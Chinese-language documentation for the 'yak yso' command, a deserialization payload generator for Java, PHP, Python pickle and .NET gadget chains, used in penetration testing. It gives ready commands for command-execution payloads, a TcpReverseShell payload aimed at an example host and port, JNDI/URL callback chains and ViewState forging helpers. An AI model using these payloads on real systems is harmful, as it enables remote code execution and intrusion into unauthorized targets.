# 反序列化载荷生成（yso / php / python / dotnet）

> 覆盖 Java、PHP、Python、.NET 四类反序列化载荷生成。
> 本文档对应 `common/yso`、`common/gadget/{php,pickle,dotnet}`（`pickle` 包对外以 `python` 命名空间暴露） 与 `yak yso` 子命令。

## 1. 快速开始

```bat
:: 不带参数：显示用法总览 + Java 链列表（等价于 --list 的 Java 部分）
yak yso

:: 列出某语言支持的全部链与参数签名
yak yso --list                       :: Java
yak yso --lang php --list
yak yso --lang python --list
yak yso --lang dotnet --list

:: 生成 payload：-b 输出 base64，-o 输出原始字节
yak yso -b  CommonsCollections6 raw_cmd "cmd:whoami"
yak yso -o  out.ser CommonsCollections6 raw_cmd "cmd:whoami"
yak yso --lang php    -o laravel.bin LaravelRCE1 system id
yak yso --lang python -o pik.bin     CreateOSSystem id
yak yso --lang dotnet -o dn.bin      CreateTypeConfuseDelegate cmd "/c calc" BinaryFormatter
```

命令行参数约定：

| 位置 | 含义 |
|---|---|
| `--lang` | `java`（默认）/ `php` / `python`（别名 `pickle`）/ `dotnet` |
| 第 1 个参数 | gadget 名（Java）或链/函数名（其它语言） |
| 第 2 个参数 | Java 专用：链函数名，如 `raw_cmd` |
| 其余参数 | 按函数签名的位置参数（string / int / bool / []byte） |

Java 的链参数用 `k:v,k:v` 形式，例如 `"cmd:whoami,position:header"`。

## 2. Java（yak yso）

- **47 个 gadget**：CommonsCollections 1–11 / 6Lite / K1–K4、CommonsBeanutils 1/2/3（含 `_183`）、
  Jdk7u21、Jdk8u20、Spring1/2、Groovy1、ROME、Vaadin1、JBossInterceptors1、Hibernate1/2、Click1、
  BeanShell1、JSON1、JavassistWeld1、MozillaRhino1/2、URLDNS、FindClassByDNS、FindAllClassesByDNS、
  FindClassByBomb、SimplePrincipalCollection、C3P0、C3P0_LowVer、Clojure、Jython、GWT
- **13 个利用类**：RuntimeExec、ProcessImplExec、ProcessBuilderExec、Sleep、TcpReverse、TcpReverseShell、
  SpringEcho、TomcatEcho、MultiEcho、DNSLog、ModifyTomcatMaxHeaderSize、EmptyClassInTemplate、TemplateImplClassLoader
- **链函数**：`raw_cmd`、`win_cmd`、`linux_cmd`、`bcel`、`bcel_with_args`、`loadjar`、`loadjar_with_args`、
  `jndi`、`dnslog`、`httplog`、`class`、`class-dnslog`、`mozilla_defining_class_loader`、`python_code`

```bat
:: 回显
yak yso -b CommonsCollections2 SpringEcho "cmd:whoami,position:header"
:: 反连
yak yso -b CommonsCollections5 TcpReverseShell "host:1.2.3.4,port:4444"
:: BCEL 类加载
yak yso -b CommonsCollections6 bcel "bcel:$$BCEL$$..."
:: Shiro
yak yso -b SimplePrincipalCollection raw_cmd "cmd:whoami"
:: Jython（python_code 链）
yak yso -b Jython python_code "code:import os;os.system('id')"
:: GWT：_name 默认随机，可指定
yak yso -b GWT raw_cmd "cmd:whoami"
yak yso -b GWT raw_cmd "cmd:whoami,name:abcd"
```

## 3. PHP（phpggc 移植，56 条链 + 13 个序列化辅助）

| 家族 | 数量 | 链名 |
|---|---|---|
| Laravel | 22 | LaravelRCE1..22 |
| Symfony | 16 | SymfonyRCE1..16 |
| Monolog | 9 | MonologRCE1..9 |
| WordPress | 2 | WordPressRCE1/2 |
| Magento2 | 2 | Magento2FD1/2 |
| Doctrine | 2 | DoctrineRCE1/2 |
| Guzzle | 1 | GuzzleRCE1 |
| GuzzleInfo | 1 | GuzzleINFO1 |
| MonologFW | 1 | MonologFW1 |

辅助函数（手工拼 payload）：`Object`、`Protected`、`Private`、`Str`、`ArrayOf`、`Ref`、`RefBinding`、
`Null`、`Enum`、`Float`、`Bool`、`Int`、`Custom`

参数签名分三类，位置传参：

```bat
:: (function, parameter)
yak yso --lang php LaravelRCE1 system id
yak yso --lang php MonologRCE6 system id
yak yso --lang php WordPressRCE1 system id

:: (code)
yak yso --lang php LaravelRCE5 "<?php system('id');?>"
yak yso --lang php DoctrineRCE1 "system('id')"

:: (command)
yak yso --lang php SymfonyRCE1 "id"
```

## 4. Python（pickle 协议，22 个函数）

> 命名空间与 `--lang` 同时接受 `python` 和 `pickle`（别名，实现相同）。推荐用 `python`。

- 预设：`CreateOSSystem(cmd)`、`CreateNTSystem(cmd)`、`CreateExec(code)`、`CreateEval(expr)`、
  `CreateSubprocessPopen(argv)`
- 组装：`Call(module, attr, ...args)`、`Method(obj, name, ...args)`、`Build(obj, state)`、`Dump(fragment)`、
  `Str/Int/Bool/None/TupleOf/ListOf/DictOf`、`Global(module, attr)`、`BinUnicode/ShortBinUnicode/BinBytes/ShortBinBytes`
- 解析：`Disassemble(bytes)` —— 把任意 pickle 流转成 opcode 列表，用于审阅或调试

```bat
yak yso --lang python CreateOSSystem id
yak yso --lang python CreateEval "__import__('os').system('id')"
```

## 5. .NET（23 个导出）

- 序列化格式：`BinaryFormatter`、`LOSFormatter`、`SOAPFormatter`、`SOAPFormatterWithExceptions`
- Gadget：`CreateTypeConfuseDelegate`、`CreateTextFormattingRunProperties`、`CreateWindowsIdentity`、
  `CreateClaimsPrincipal`、`CreateObjectDataProvider`、`CreateDataSet`、`CreateDataSetTypeSpoof`、
  `CreateDataSetXMLDiffGram`（签名多为 `(program, args, formatter)`）
- 类加载 / 其它：`CreateObjectRef(url, formatter)`、`CreateVeeamCryptoKeyInfo(url, formatter)`、
  `CreateDLLReflection`、`CreateAxHostStateDLL`
- ViewState：`CreateViewstatePayload`、`GenerateViewstateHMAC`、`EncryptViewState`、`Protect`、
  `DeriveKeys`、`FormatLOS`、`ReadGadget`

```bat
yak yso --lang dotnet CreateTypeConfuseDelegate cmd "/c calc" BinaryFormatter
yak yso --lang dotnet CreateTextFormattingRunProperties cmd "/c whoami" BinaryFormatter
yak yso --lang dotnet CreateObjectRef "http://example/x" BinaryFormatter
```

## 6. 脚本 API

```yak
// Java
raw = yso.ToBytes(yso.GetCommonsCollections6JavaObject('whoami'))

// PHP（返回 []byte）
b = php.LaravelRCE1('system', 'id')

// pickle（返回 []byte, bool）
b, ok = python.CreateOSSystem('id')

// .NET（返回 string, bool）
s, ok = dotnet.CreateTypeConfuseDelegate('cmd', '/c calc', dotnet.BinaryFormatter)
```

## 7. 注意事项

1. Java 的 `-b` 会把日志一起打到 stdout/stderr，脚本解析时取以 `rO0AB` 开头的那行；落文件请用 `-o`。
2. `name:` 参数目前只对 GWT 生效（默认随机 4 字母，同时替换 class 常量池里的类名）。
3. `Myfaces1/2` 暂未开放：模板占位符位于 `TC_BLOCKDATA`，需要 yserx 支持 blockdata 收尾标记。
4. 本目录能力属于攻击载荷生成器，仅限授权环境使用。
5. 第三方代码来源与许可证声明见 `common/gadget/NOTICE.md`（Apache-2.0）。
